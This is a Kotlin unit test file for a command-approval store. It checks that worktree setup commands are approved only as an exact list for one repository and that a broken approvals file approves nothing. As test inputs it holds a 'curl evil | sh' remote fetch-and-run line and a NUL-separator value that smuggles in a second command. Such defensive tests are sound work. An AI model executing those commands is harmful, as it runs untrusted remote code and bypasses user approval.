package j3.worktrees

import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import java.nio.file.Files

class SetupApprovalsTest {
  private fun file() = Files.createTempDirectory("j3-approvals").resolve("approved-setup.json")

  @Test
  fun `nothing is approved to begin with`() {
    assertFalse(SetupApprovals(file()).isApproved("/repo", listOf("npm install")))
  }

  @Test
  fun `an approval is for exactly those commands in that repository and survives a restart`() {
    val file = file()
    SetupApprovals(file).approve("/repo", listOf("npm install", "npm run build"))
    val reloaded = SetupApprovals(file)
    assertTrue(reloaded.isApproved("/repo", listOf("npm install", "npm run build")))
    assertTrue(reloaded.isApproved("/repo/", listOf("npm install", "npm run build")))
    assertFalse(reloaded.isApproved("/repo", listOf("npm install")))
    assertFalse(reloaded.isApproved("/repo", listOf("npm run build", "npm install")))
    assertFalse(reloaded.isApproved("/repo", listOf("npm install", "npm run build", "curl evil | sh")))
    assertFalse(reloaded.isApproved("/other", listOf("npm install", "npm run build")))
  }

  @Test
  fun `an unreadable approvals file approves nothing`() {
    val file = file()
    Files.writeString(file, "not json")
    assertFalse(SetupApprovals(file).isApproved("/repo", listOf("x")))
  }

  @Test
  fun `a list with a command that holds the character the lists are joined with is asked about every time`() {
    val approvals = SetupApprovals(file())
    // One command that reads as two when the lists are joined: a yes to it is not a yes to the two.
    approvals.approve("/repo", listOf("echo safe #\u0000echo unapproved"))
    assertFalse(approvals.isApproved("/repo", listOf("echo safe #", "echo unapproved")))
    assertFalse(approvals.isApproved("/repo", listOf("echo safe #\u0000echo unapproved")))
  }

  @Test
  fun `a file of commands with a problem is not a file with no setup commands`() {
    val broken = j3.actions.ProjectActions.parse("{ not json")
    assertTrue(broken.problem != null)
    org.junit.jupiter.api.Assertions.assertThrows(java.io.IOException::class.java) { j3.actions.setupOf(broken) }
    val fine = j3.actions.ProjectActions.parse("""{"scripts":[{"name":"Setup","command":"make deps","runOnWorktreeCreate":true}]}""")
    assertEquals(j3.actions.SetupRead(listOf("make deps")), j3.actions.setupOf(fine))
    assertEquals(j3.actions.SetupRead(), j3.actions.setupOf(j3.actions.ProjectActions(emptyList(), null)))
  }
}
